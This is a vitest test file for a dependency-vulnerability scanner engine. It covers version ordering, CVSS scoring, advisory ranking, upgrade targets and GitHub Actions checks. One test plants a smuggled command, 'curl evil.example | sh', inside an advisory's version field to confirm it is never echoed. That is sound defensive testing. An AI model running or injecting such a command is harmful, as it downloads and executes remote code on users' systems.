// Cyber Safe's engine (src/cyber-engine.mjs): the version to go to, the order, what is never left out, what a project
// already ran, and the GitHub Actions. Every source is a stand-in.
import { describe, expect, it } from "vitest";
import { actionAnswers, actionFindings, advisories, allows, byPackage, chooseTargets, compareVersions, cvss3, exposures, fixFor, impactOf, jump, lookUp, MAX_ADVISORIES, packageFindings, updatesFor } from "../src/cyber-engine.mjs";

const NOW = new Date("2026-12-29T12:00:00Z");
type Vuln = Record<string, unknown> & { id: string };
const vuln = (id: string, name: string, ranges: [string, string | null][], o: Record<string, unknown> = {}): Vuln => ({
  id, summary: `${id} summary`, published: "2026-06-01T00:00:00Z", database_specific: { severity: "HIGH" },
  affected: [{ package: { name, ecosystem: "npm" }, ranges: [{ type: "SEMVER", events: ranges.flatMap(([introduced, fixed]) => [{ introduced }, ...(fixed ? [{ fixed }] : [])]) }] }], ...o,
});
const npm = (name: string, version: string, o: Record<string, unknown> = {}) => ({ eco: "npm", name, version, ...o });
const one = (c: object, v: Vuln[], kev: object[] = []) => packageFindings([c], new Map([[0, v]]), kev, NOW);

/** Stand-ins for every source: OSV answers from `db` by package and range, npm from `latest`. */
function sources(db: Record<string, Vuln[]>, latest: Record<string, string> = {}, o: { osv?: boolean; vulnFails?: string[]; kev?: object[]; epss?: Record<string, number> } = {}) {
  const asked: string[] = [];
  const all = new Map(Object.values(db).flat().map((v) => [v.id, v]));
  const f = async (u: string, init?: { body?: string }): Promise<Response> => {
    asked.push(u);
    if (u.includes("cisa.gov")) return Response.json({ dateReleased: "2026-12-28T00:00:00Z", vulnerabilities: o.kev ?? [{ cveID: "CVE-1999-0001" }] });
    if (u.endsWith("/querybatch")) {
      if (o.osv === false) return new Response("down", { status: 503 });
      const { queries } = JSON.parse(init!.body!) as { queries: { package: { name: string }; version: string }[] };
      return Response.json({ results: queries.map((q) => ({ vulns: (db[q.package.name] ?? []).filter((v) => {
        const events = (v as { affected: { ranges: { events: Record<string, string>[] }[] }[] }).affected[0]!.ranges[0]!.events;
        let open: string | null = null;
        for (const e of events) {
          if (e.introduced !== undefined) open = e.introduced;
          else if (open !== null && compareVersions(q.version, open) >= 0 && compareVersions(q.version, e.fixed) < 0) return true;
          else open = null;
        }
        return open !== null && compareVersions(q.version, open) >= 0;
      }).map((v) => ({ id: v.id })) })) });
    }
    if (u.includes("/v1/vulns/")) {
      const id = decodeURIComponent(u.split("/vulns/")[1]!);
      return o.vulnFails?.includes(id) ? new Response("", { status: 500 }) : Response.json(all.get(id));
    }
    if (u.includes("first.org")) return Response.json({ data: Object.entries(o.epss ?? {}).map(([cve, epss]) => ({ cve, epss: String(epss), date: "2026-12-29" })) });
    if (u.includes("dist-tags")) {
      const name = decodeURIComponent(u.split("/package/")[1]!.replace("/dist-tags", ""));
      return latest[name] ? Response.json({ latest: latest[name] }) : new Response("", { status: 404 });
    }
    return new Response("", { status: 404 });
  };
  return { f, asked };
}

describe("versions", () => {
  it("orders releases, pre-releases and the words Java and Python add", () => {
    const order = ["1.0.0-alpha.2", "1.0.0-alpha.10", "1.0.0-beta.1", "1.0.0-rc.1", "1.0.0", "1.0.1", "1.2.0", "1.10.0", "2.0.0"];
    for (let i = 1; i < order.length; i++) expect(compareVersions(order[i - 1]!, order[i]!), `${order[i - 1]} < ${order[i]}`).toBeLessThan(0);
    expect(compareVersions("5.3.18.RELEASE", "5.3.18")).toBe(0);
    expect(compareVersions("1.0.post1", "1.0")).toBeGreaterThan(0);
    expect(compareVersions("not a version", "1.0")).toBe(0);
    expect([jump("1.2.3", "2.0.0"), jump("1.2.3", "1.3.0"), jump("1.2.3", "1.2.4"), jump("2.0.0", "1.9.9")]).toEqual(["major", "minor", "patch", null]);
  });

  it("takes the fix of the line that is installed, never an older line's", () => {
    const v = vuln("GHSA-1", "next", [["12.0.0", "12.3.5"], ["13.0.0", "13.5.9"], ["16.0.0", "16.4.5"]]);
    expect(fixFor(v, npm("next", "16.3.8"))).toBe("16.4.5");
    expect(fixFor(v, npm("next", "13.1.0"))).toBe("13.5.9");
    // the line it is in was never fixed: the next one that is
    expect(fixFor(vuln("GHSA-2", "a", [["1.0.0", null]]), npm("a", "1.5.0"))).toBeNull();
    expect(fixFor(vuln("GHSA-3", "a", [["1.0.0", "1.0.9"], ["2.0.0", null], ["3.0.0", "3.2.0"]]), npm("a", "2.4.0"))).toBe("3.2.0");
  });

  it("scores CVSS 3 as FIRST does", () => {
    expect(cvss3("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H")).toBe(9.8);
    expect(cvss3("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N")).toBe(6.1);
    expect(cvss3("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H")).toBe(10);
    expect(cvss3("CVSS:4.0/AV:N")).toBeNull();
  });
});

describe("findings", () => {
  it("counts one flaw once when several databases name it, with every CVE id", () => {
    const f = one(npm("a", "1.0.0"), [vuln("CVE-2026-1", "a", [["0", "1.1.0"]], { aliases: ["GHSA-x"], database_specific: {} }), vuln("GHSA-x", "a", [["0", "1.1.0"]], { aliases: ["CVE-2026-1"] })]);
    expect(f.map((x: { id: string; cves: string[]; severity: string }) => [x.id, x.cves, x.severity])).toEqual([["GHSA-x", ["CVE-2026-1"], "HIGH"]]);
  });

  it("leaves out an advisory that was withdrawn", () => {
    expect(one(npm("a", "1.0.0"), [vuln("GHSA-1", "a", [["0", "2.0.0"]], { withdrawn: "2026-07-01T00:00:00Z" })])).toEqual([]);
  });

  it("puts malicious code first, then what is exploited, and a developer's tool under the same flaw in the app", () => {
    const kev = [{ cveID: "CVE-2026-9", dateAdded: "2026-08-01" }];
    const list = packageFindings(
      [npm("evil", "1.0.0", { dev: true }), npm("used", "1.0.0", { dev: false, direct: true }), npm("tool", "1.0.0", { dev: true, direct: true })],
      new Map([[0, [vuln("MAL-2026-1", "evil", [["0", null]], { database_specific: {} })]], [1, [vuln("GHSA-u", "used", [["0", "1.1.0"]], { aliases: ["CVE-2026-9"] })]], [2, [vuln("GHSA-t", "tool", [["0", "1.1.0"]], { aliases: ["CVE-2026-9"] })]]]), kev, NOW);
    expect(list.map((x: { component: string; kind: string }) => [x.component, x.kind])).toEqual([["evil", "malware"], ["used", "exploited"], ["tool", "exploited"]]);
    expect(list[0].score).toBe(100);
    expect(list[0].fixed).toBeNull();
    expect(list[0].steps[0]).toContain("Remove evil 1.0.0 now");
    expect(list[1].score).toBeGreaterThan(list[2].score);
    expect(list[2].steps.join(" ")).toContain("Only your developer tools use it");
  });

  it("puts a critical flaw anyone can use in the app above a developer's tool that is used in attacks", () => {
    const open = { database_specific: { severity: "CRITICAL" }, severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" }] };
    const list = packageFindings([npm("tool", "1.0.0", { dev: true, direct: true }), npm("next", "1.0.0", { dev: false, direct: true }), npm("inner", "1.0.0", { dev: false, direct: false })],
      new Map([[0, [vuln("GHSA-t", "tool", [["0", "1.1.0"]], { ...open, aliases: ["CVE-2026-9"] })]], [1, [vuln("GHSA-n", "next", [["0", "1.1.0"]], open)]], [2, [vuln("GHSA-i", "inner", [["0", "1.1.0"]], open)]]]), [{ cveID: "CVE-2026-9", dateAdded: "2026-08-01" }], NOW);
    expect(list.map((x: { component: string; band: string }) => [x.component, x.band])).toEqual([["next", "Act now"], ["inner", "Today"], ["tool", "Today"]]);
  });

  it("says when a flaw applies in the advisory's own words", () => {
    expect(impactOf({ id: "x", details: "## Summary\nShort.\n\n## Impact\nApps that use the **Image** route with `x`.\n\n## Patches\nUpgrade." })).toBe("Apps that use the Image route with x.");
    expect(impactOf({ id: "x" })).toBeNull();
  });
});

describe("the look-up", () => {
  it("reads every advisory, not the first sixty, and counts the ones it could not read", async () => {
    const many = Array.from({ length: 130 }, (_, i) => vuln(`GHSA-${i}`, "big", [["0", `1.0.${i + 1}`]], { aliases: [`CVE-2026-${1000 + i}`] }));
    const { f } = sources({ big: many }, {}, { vulnFails: ["GHSA-7"] });
    const r = await advisories(f, [npm("big", "1.0.0")]);
    expect(MAX_ADVISORIES).toBeGreaterThanOrEqual(600);
    expect([r!.total, r!.unread, r!.osv.get(0).length]).toEqual([130, 1, 130]);
    const l = await lookUp(f, [npm("big", "1.0.0")], NOW);
    expect(l.findings).toHaveLength(130);
    expect(l.findings.filter((x: { severity: string }) => x.severity === "UNKNOWN")).toHaveLength(1);
    expect(l.packages[0].to).toBe("1.0.130");
  });

  it("asks again about the version it recommends, and goes to a clean one", async () => {
    // 1.4.0 ends the first flaw and has another of its own; 1.6.0 is clean
    const db = { a: [vuln("GHSA-old", "a", [["0", "1.4.0"]]), vuln("GHSA-new", "a", [["1.4.0", "1.6.0"]])] };
    const { f } = sources(db, { a: "1.6.0" });
    const r = await lookUp(f, [npm("a", "1.0.0", { direct: true })], NOW);
    expect(r.packages.map((p: { to: string; left: number }) => [p.to, p.left])).toEqual([["1.6.0", 0]]);
    // and not further than it has to: 1.6.0, though 3.0.0 is out and clean too
    const far = await lookUp(sources(db, { a: "3.0.0" }).f, [npm("a", "1.0.0", { direct: true })], NOW);
    expect(far.packages.map((p: { to: string; left: number; latest: string }) => [p.to, p.left, p.latest])).toEqual([["1.6.0", 0, "3.0.0"]]);
    // nothing clean exists: the better of the two, and it says what is left
    const bad = sources({ a: [...db.a, vuln("GHSA-all", "a", [["0", null]])] }, { a: "1.6.0" });
    const s = await lookUp(bad.f, [npm("a", "1.0.0", { direct: true })], NOW);
    expect(s.packages.map((p: { to: string; left: number }) => [p.to, p.left])).toEqual([["1.6.0", 1]]);
  });

  it("never recommends going back", async () => {
    const { f } = sources({ a: [vuln("GHSA-1", "a", [["1.0.0", "1.2.0"], ["3.0.0", "3.0.9"]])] }, { a: "3.4.0" });
    const r = await lookUp(f, [npm("a", "3.0.1", { direct: true })], NOW);
    expect(compareVersions(r.packages[0].to, "3.0.1")).toBeGreaterThan(0);
    // the registry's newest is older than what is installed (a pre-release): nothing to go to is not a downgrade
    const t = await chooseTargets(sources({}).f, one(npm("b", "9.0.0"), [vuln("GHSA-2", "b", [["0", null]])]), new Map([["npm|b", { version: "8.0.0", at: null }]]));
    expect([...t.values()][0].to).toBeNull();
  });

  it("says OSV was not reached instead of all clear", async () => {
    const r = await lookUp(sources({}, {}, { osv: false }).f, [npm("a", "1.0.0")], NOW);
    expect(r.sources.osv).toBe(false);
    expect(r.packages).toEqual([]);
    const dead = await lookUp(async () => { throw new Error("offline"); }, [npm("a", "1.0.0")], NOW);
    expect([dead.sources.osv, dead.sources.kev]).toEqual([false, false]);
  });

  it("raises a flaw FIRST gives a high chance, and sends only names, versions and CVE ids", async () => {
    const db = { a: [vuln("GHSA-1", "a", [["0", "1.1.0"]], { aliases: ["CVE-2026-1"] })] };
    const low = await lookUp(sources(db).f, [npm("a", "1.0.0")], NOW);
    const { f, asked } = sources(db, {}, { epss: { "CVE-2026-1": 0.7 } });
    const high = await lookUp(f, [npm("a", "1.0.0", { via: "secret-project" })], NOW);
    expect(high.packages[0].score).toBe(low.packages[0].score + 10);
    expect(asked.join(" ")).not.toContain("secret-project");
  });

  it("raises a flaw somebody showed how to use, and calls one CISA sees used exploited", async () => {
    const db = { a: [vuln("GHSA-1", "a", [["0", "1.1.0"]], { aliases: ["CVE-2026-1"] })] };
    const look = async (exploit: string | null) => (await lookUp(sources(db).f, [npm("a", "1.0.0")], NOW, { facts: async (_: unknown, cves: string[]) => ({ ok: true, by: new Map(cves.map((c) => [c, { exploit, automatable: null }])) }) })).packages[0];
    const [none, shown, used] = [await look("none seen"), await look("public"), await look("active")];
    expect(shown.score).toBe(none.score + 10);
    expect([none.flaws[0].exploit, shown.flaws[0].exploit, used.kind]).toEqual([undefined, "public", "exploited"]);
  });

  it("says what to do when another package holds the fixed version back", async () => {
    const step = async (fixed: string) => (await lookUp(sources({ a: [vuln("GHSA-1", "a", [["0", fixed]])] }).f, [npm("a", "1.0.0", { direct: false, via: "big" })], NOW)).packages[0].steps[0];
    expect(await step("1.1.0")).toBe("Upgrade a to 1.1.0 or later (big brings it in) and deploy.");
    expect(await step("2.0.0")).toContain("upgrade big first");
    // two flaws, two fixes: the step names the version the row does
    const two = (await lookUp(sources({ a: [vuln("GHSA-1", "a", [["0", "1.1.0"]]), vuln("GHSA-2", "a", [["0", "1.4.0"]])] }).f, [npm("a", "1.0.0")], NOW)).packages[0];
    expect([two.to, two.steps[0]]).toEqual(["1.4.0", "Upgrade a to 1.4.0 or later and deploy."]);
  });

  it("groups a package's flaws under one upgrade", () => {
    const f = one(npm("a", "1.0.0"), [vuln("GHSA-1", "a", [["0", "1.0.5"]]), vuln("GHSA-2", "a", [["0", "1.2.0"]], { database_specific: { severity: "CRITICAL" } }), vuln("GHSA-3", "a", [["0", "1.1.0"]], { database_specific: { severity: "LOW" } })]);
    const p = byPackage(f);
    expect(p).toHaveLength(1);
    expect([p[0].to, p[0].jump, p[0].counts, p[0].flaws.length]).toEqual(["1.2.0", "minor", { critical: 1, high: 1, low: 1 }, 3]);
  });

  it("lists the project's own packages that are behind, the ones that end a flaw first", () => {
    const comps = [npm("a", "1.0.0", { direct: true }), npm("b", "1.0.0", { direct: true }), npm("inner", "1.0.0", { direct: false }), npm("same", "2.0.0", { direct: true }), npm("dead", "2.0.0", { direct: true, deprecated: "use x" })];
    const latest = new Map([["npm|a", { version: "1.0.1" }], ["npm|b", { version: "2.0.0" }], ["npm|inner", { version: "9.0.0" }], ["npm|same", { version: "2.0.0" }], ["npm|dead", { version: "2.0.0" }]]);
    const packages = byPackage(one(comps[0]!, [vuln("GHSA-1", "a", [["0", "1.0.1"]])]));
    expect(updatesFor(comps, latest, packages).map((u: { name: string; latest: string | null; jump: string | null }) => [u.name, u.latest, u.jump])).toEqual([["a", "1.0.1", "patch"], ["dead", null, null], ["b", "2.0.0", "major"]]);
  });
});

describe("what a project already ran", () => {
  const kev = [{ cveID: "CVE-2026-5", dateAdded: "2026-07-01" }];
  const past = (name: string, first: string, last: string | null, dev = false) => ({ eco: "npm", name, version: "1.0.0", first, last, dev });
  const run = (p: object, v: Vuln) => exposures([p], new Map([[0, [v]]]), kev, NOW).map((x: { what: string; days: number }) => [x.what, x.days]);

  it("names malicious code however short it was there", () => {
    expect(run(past("m", "2026-09-08T10:00:00Z", "2026-09-08T14:00:00Z"), vuln("MAL-1", "m", [["0", null]]))).toEqual([["malware", 0]]);
  });

  it("counts the days a flaw was known while it was there, not the days before", () => {
    const v = vuln("GHSA-5", "a", [["0", "1.1.0"]], { aliases: ["CVE-2026-5"], published: "2026-06-21T00:00:00Z" });
    expect(run(past("a", "2026-01-01T00:00:00Z", "2026-07-11T00:00:00Z"), v)).toEqual([["exploited", 20]]);
    // it was upgraded before anyone knew
    expect(run(past("a", "2026-01-01T00:00:00Z", "2026-06-01T00:00:00Z"), v)).toEqual([]);
  });

  it("names a critical flaw kept after its fix, only in what the app ran and only once it is over", () => {
    const v = vuln("GHSA-6", "a", [["0", "1.1.0"]], { published: "2026-06-01T00:00:00Z", database_specific: { severity: "CRITICAL" } });
    expect(run(past("a", "2026-01-01T00:00:00Z", "2026-06-25T00:00:00Z"), v)).toEqual([["open", 24]]);
    expect(run(past("a", "2026-01-01T00:00:00Z", "2026-06-25T00:00:00Z", true), v)).toEqual([]);
    // still there: it is in the list of what to fix now
    expect(run(past("a", "2026-01-01T00:00:00Z", null), v)).toEqual([]);
  });
});

describe("GitHub Actions", () => {
  const TJ = { id: "GHSA-mrrh", summary: "tj-actions changed-files leaks secrets", published: "2025-03-15T00:00:00Z", aliases: ["CVE-2025-30066"], database_specific: { severity: "HIGH", cwe_ids: ["CWE-506"] }, affected: [{ package: { ecosystem: "GitHub Actions", name: "tj-actions/changed-files" }, ranges: [{ type: "ECOSYSTEM", events: [{ introduced: "0" }, { fixed: "46.0.1" }] }] }] };
  const f = async (_: string, init?: { body?: string }) => Response.json({ vulns: JSON.parse(init!.body!).package.name === "tj-actions/changed-files" ? [TJ] : [] });
  const kev = [{ cveID: "CVE-2025-30066", dateAdded: "2025-03-18" }];
  const at = async (version: string, pinned = false) => {
    const uses = [{ name: "tj-actions/changed-files", version, pinned }, { name: "actions/checkout", version: "v4" }];
    return actionFindings(await actionAnswers(f, uses), uses, kev, NOW);
  };

  it("matches a moving tag as the last release it stands for", async () => {
    expect((await at("v45")).map((x: { component: string; kind: string; fixed: string }) => [x.component, x.kind, x.fixed])).toEqual([["tj-actions/changed-files", "exploited", "46.0.1"]]);
    expect(await at("v45.0")).toHaveLength(1);
    expect(await at("v45.0.7", true)).toHaveLength(1);
    expect(await at("v45.0.7")).toHaveLength(1);
    expect(await at("v46")).toEqual([]);
    expect(await at("v47")).toEqual([]);
  });

  it("says so when they could not be looked up", async () => {
    expect((await actionAnswers(async () => new Response("", { status: 500 }), [{ name: "a/b", version: "v1" }])).ok).toBe(false);
  });
});

describe("an answer that is short, odd or late is never read as all clear", () => {
  const bad = vuln("GHSA-bad", "lodash", [["0", "4.17.21"]], { database_specific: { severity: "CRITICAL" } });
  const list = [npm("lodash", "4.17.0")];
  type Fetch = (u: string, init?: { body?: string }) => Promise<Response>;
  /** The stand-ins, with one address answered by `with_`. */
  const over = (part: string, with_: Fetch, db: Record<string, Vuln[]> = { lodash: [bad] }, latest: Record<string, string> = {}): Fetch => {
    const { f } = sources(db, latest);
    return (u, init) => (u.includes(part) ? with_(u, init) : f(u, init));
  };
  const look = (f: Fetch, l: object[] = list) => lookUp(f as never, l as never, NOW);

  it("OSV has to answer about every package asked", async () => {
    for (const body of [{}, null, [], { results: [] }, { results: {} }, { results: [null] }]) expect((await look(over("/querybatch", async () => Response.json(body)))).sources.osv, JSON.stringify(body)).toBe(false);
    // the same page for ever
    expect((await look(over("/querybatch", async () => Response.json({ results: [{ vulns: [{ id: "GHSA-bad" }], next_page_token: "x" }] })))).sources.osv).toBe(false);
  });

  it("a flaw whose text did not come is named, not put off", async () => {
    for (const body of [{}, null, { id: "GHSA-other" }, { ...bad, affected: {} }, { ...bad, published: {} }]) {
      const r = await look(over("/v1/vulns/", async () => Response.json(body)));
      expect(r.sources.unread, JSON.stringify(body)).toBe(1);
      expect(r.packages[0]).toMatchObject({ name: "lodash", unread: true });
      expect(r.packages[0].score).toBeGreaterThanOrEqual(40);
    }
  });

  it("reads what the app runs first when there are more advisories than it reads", async () => {
    const db: Record<string, Vuln[]> = { lodash: [bad] };
    const many = Array.from({ length: MAX_ADVISORIES }, (_, i) => {
      db[`dev${i}`] = [vuln(`GHSA-${i}`, `dev${i}`, [["0", "2.0.0"]], { database_specific: { severity: "LOW" } })];
      return npm(`dev${i}`, "1.0.0", { dev: true });
    });
    const r = await look(sources(db).f, [...many, npm("lodash", "4.17.0")]);
    expect(r.packages[0]).toMatchObject({ name: "lodash", to: "4.17.21" });
    expect(r.packages[0].unread).toBeUndefined();
    expect(r.sources.unread).toBe(1);
  });

  it("never sends anybody to a malicious release", async () => {
    const db = { lodash: [bad, vuln("GHSA-low", "lodash", [["4.17.21", "4.17.22"]], { database_specific: { severity: "LOW" } }), vuln("MAL-2026-1", "lodash", [["4.17.22", null]])] };
    const r = await look(sources(db, { lodash: "4.17.22" }).f);
    expect(r.packages[0].to).toBe("4.17.21");
    expect(r.packages[0].latest).toBeUndefined();
    // and a package that is fine today is not to be updated to one
    const fine = await look(sources({ left: [vuln("MAL-2026-2", "left", [["2.0.0", null]])] }, { left: "2.0.0" }).f, [npm("left", "1.0.0", { direct: true })]);
    expect(fine.packages).toEqual([]);
    expect(fine.updates[0]).toMatchObject({ name: "left", latest: null, malicious: "2.0.0" });
  });

  it("says when the version to go to was not checked, and then names only the one the advisories name", async () => {
    let n = 0;
    const { f } = sources({ lodash: [bad] }, { lodash: "5.0.0" });
    const r = await look((u, init) => (u.includes("/querybatch") && n++ ? Promise.resolve(new Response("", { status: 500 })) : f(u, init)));
    expect(r.packages[0].to).toBe("4.17.21");
    expect(r.sources.targets).toBe(false);
  });

  it("takes no sentence for a version, and one odd entry costs nothing else", async () => {
    const words = await look(sources({ lodash: [vuln("GHSA-w", "lodash", [["0", "1.0.0 && curl evil.example | sh"]])] }, { lodash: "9.9.9; run this" }).f);
    expect(JSON.stringify(words)).not.toMatch(/curl|run this/);
    const r = await look(over("cisa.gov", async () => Response.json({ dateReleased: "2026-12-28", vulnerabilities: [null, {}, { cveID: 7 }, { cveID: "CVE-2026-1", dateAdded: "2026-12-01" }] }), { lodash: [{ ...bad, aliases: ["CVE-2026-1"] }] }));
    expect(r.sources.kev).toBe(true);
    expect(r.packages[0].kind).toBe("exploited");
  });

  it("knows a Python package by any of its spellings", async () => {
    const jose = { ...bad, affected: [{ package: { name: "python-jose", ecosystem: "PyPI" }, ranges: [{ type: "ECOSYSTEM", events: [{ introduced: "0" }, { fixed: "3.4.0" }] }] }] };
    expect(fixFor(jose, { eco: "PyPI", name: "python_jose", version: "3.0.0" })).toBe("3.4.0");
  });
});

describe("a version that exists, for somebody who can take it", () => {
  /** deps.dev's list of releases beside the other sources: `gone` were withdrawn. */
  const listed = (db: Record<string, Vuln[]>, releases: Record<string, string[]>, gone: string[] = []) => {
    const { f } = sources(db);
    return async (u: string, init?: { body?: string }): Promise<Response> => {
      const name = /deps\.dev.*\/packages\/([^/]+)$/.exec(u)?.[1];
      const list = name ? releases[decodeURIComponent(name)] : undefined;
      return list ? Response.json({ versions: list.map((version) => ({ versionKey: { version }, publishedAt: "2026-06-01T00:00:00Z", ...(gone.includes(version) ? { isDeprecated: true } : {}) })) }) : f(u, init);
    };
  };
  const to = async (f: unknown, version = "1.0.0") => ((await lookUp(f, [npm("a", version, { direct: true })], NOW)).packages as { to: string | null; left: number; ends: number }[]).map((p) => [p.to, p.left, p.ends ?? p.left])[0];

  it("goes past a fix that was announced and never released", async () => {
    // the advisory says 1.2.0; what came out is 1.2.1
    expect(await to(listed({ a: [vuln("GHSA-1", "a", [["0", "1.2.0"]])] }, { a: ["1.0.0", "1.1.0", "1.2.1", "2.0.0"] }))).toEqual(["1.2.1", 0, 0]);
  });
  it("leaves out what its author withdrew, and previews", async () => {
    expect(await to(listed({ a: [vuln("GHSA-1", "a", [["0", "1.2.0"]])] }, { a: ["1.0.0", "1.2.0", "1.3.0-beta.1", "1.3.0"] }, ["1.2.0"]))).toEqual(["1.3.0", 0, 0]);
  });
  it("says how many it ends when none ends them all", async () => {
    const db = { a: [vuln("GHSA-1", "a", [["0", "1.2.0"]]), vuln("GHSA-2", "a", [["0", null]])] };
    expect(await to(listed(db, { a: ["1.0.0", "1.2.0", "1.4.0"] }))).toEqual(["1.2.0", 1, 1]);
  });
  it("says which flaws stay, how grave they are, and what the version to go to has of its own", async () => {
    const grave = (id: string, ranges: [string, string | null][], severity: string) => vuln(id, "a", ranges, { database_specific: { severity } });
    const look = async (list: Vuln[], releases: string[], latest: Record<string, string> = {}) => {
      const { f } = sources({ a: list }, latest);
      const r = await lookUp(async (u: string, init?: { body?: string }) => (/deps\.dev.*\/packages\/a$/.test(u) ? Response.json({ versions: releases.map((version) => ({ versionKey: { version }, publishedAt: "2026-06-01T00:00:00Z" })) }) : f(u, init)), [npm("a", "1.0.0", { direct: true })], NOW);
      const p = r.packages[0] as { to: string; ends?: number; left: number; own?: object[]; flaws: { id: string; stays?: boolean; unfixed?: boolean }[] };
      return { to: p.to, ends: p.ends, left: p.left, own: p.own, stays: p.flaws.filter((x) => x.stays).map((x) => x.id), unfixed: p.flaws.filter((x) => x.unfixed).map((x) => x.id), updates: (r.updates as { latest: string; flaws: number }[]).map((u) => [u.latest, u.flaws]) };
    };
    // the critical one has no fix: it is the one that stays
    expect(await look([grave("GHSA-1", [["0", "1.2.0"]], "MODERATE"), grave("GHSA-2", [["0", null]], "CRITICAL")], ["1.0.0", "1.2.0"], { a: "1.2.0" })).toEqual({ to: "1.2.0", ends: 1, left: 1, own: undefined, stays: ["GHSA-2"], unfixed: ["GHSA-2"], updates: [["1.2.0", 1]] });
    // the version that ends both has a flaw the old one has not
    expect(await look([grave("GHSA-1", [["0", "1.2.0"]], "MODERATE"), grave("GHSA-2", [["0", "1.2.0"]], "CRITICAL"), grave("GHSA-3", [["1.2.0", null]], "HIGH")], ["1.0.0", "1.2.0"], { a: "1.2.0" })).toEqual({ to: "1.2.0", ends: undefined, left: 1, own: [{ id: "GHSA-3", title: "GHSA-3 summary", severity: "HIGH" }], stays: [], unfixed: [], updates: [["1.2.0", 2]] });
    // and where one ends all, nothing stays
    expect(await look([grave("GHSA-1", [["0", "1.2.0"]], "MODERATE"), grave("GHSA-2", [["0", "1.2.0"]], "CRITICAL")], ["1.0.0", "1.2.0"], { a: "1.2.0" })).toEqual({ to: "1.2.0", ends: undefined, left: 0, own: undefined, stays: [], unfixed: [], updates: [["1.2.0", 2]] });
  });
  it("names no version when nothing published ends anything", async () => {
    expect((await to(listed({ a: [vuln("GHSA-1", "a", [["0", null]])] }, { a: ["1.0.0", "1.4.0"] })))![0]).toBeNull();
  });

  it("knows which ranges let a version in", () => {
    const cases: [string, string, boolean | null][] = [["^1.2.0", "1.9.0", true], ["^1.2.0", "2.0.0", false], ["~1.2.0", "1.3.0", false], ["8.4.31", "8.4.49", false], ["^0.2.0", "0.3.0", false], [">=1 <3", "2.5.0", true], ["^1 || ^2", "2.1.0", true], ["*", "9.0.0", true]];
    for (const [range, version, ok] of cases) expect(allows(range, version), `${range} and ${version}`).toBe(ok);
    expect(allows("workspace:*", "1.0.0") === false).toBe(false);
  });

  it("a notice that nobody looks after a package is not a flaw", async () => {
    const note = vuln("RUSTSEC-2025-0001", "a", [["0", null]], { summary: "a is unmaintained", affected: [{ package: { name: "a", ecosystem: "npm" }, ranges: [{ type: "SEMVER", events: [{ introduced: "0" }] }], database_specific: { informational: "unmaintained" } }] });
    const r = await lookUp(sources({ a: [note] }).f, [npm("a", "1.0.0", { direct: true })], NOW);
    expect(r.findings).toEqual([]);
  });

  it("knows a flaw used in attacks by its CVE, when only a link names it", async () => {
    const v = vuln("GHSA-react", "a", [["0", "1.2.0"]], { references: [{ type: "ADVISORY", url: "https://nvd.nist.gov/vuln/detail/CVE-2025-55182" }] });
    const { f } = sources({ a: [v] }, {}, { kev: [{ cveID: "CVE-2025-55182", dateAdded: "2025-12-05", vulnerabilityName: "x" }] });
    expect((await lookUp(f, [npm("a", "1.0.0", { direct: true })], NOW)).findings.map((x: { kind: string }) => x.kind)).toEqual(["exploited"]);
  });
});
